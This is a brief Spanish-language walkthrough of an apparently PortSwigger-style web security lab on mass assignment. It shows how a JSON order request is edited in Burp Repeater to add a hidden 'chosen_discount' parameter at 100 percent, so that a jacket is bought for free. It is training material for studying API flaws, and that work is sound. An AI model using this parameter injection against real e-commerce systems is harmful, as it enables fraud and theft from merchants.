## Laboratorio 
Exploiting a mass assignment vulnerability

## Objetivo
To solve the lab, find and exploit a mass assignment vulnerability to buy a Lightweight l33t Leather Jacket. You can log in to your own account using the following credentials: wiener:peter.

## Required knowledge
To solve this lab, you'll need to know:

- What mass assignment is.
- Why mass assignment may result in hidden parameters.
- How to identify hidden parameters.
- How to exploit mass assignment vulnerabilities.
- These points are covered in our API Testing Academy topic.
## Herramientas
- Burpsuite
- Navegador

## Paso a paso
- Primero ingresamos con nuestras credenciales wiener: peter
- Entramos a un producto y lo agregamos al carrito
- Luego apretamos place order
- Buscamos el post en proxy, y lo mandamos al repeater
-En el repeater editamos esto:

{
  "chosen_products": [
    {
      "product_id": "1",
      "quantity": 1
    }
  ]
}
- Por esto:

{
  "chosen_discount": {
    "percentage": 100
  },
  "chosen_products": [
    {
      "product_id": "1",
      "quantity": 1
    }
  ]
}

Y nos devuelve 201 created.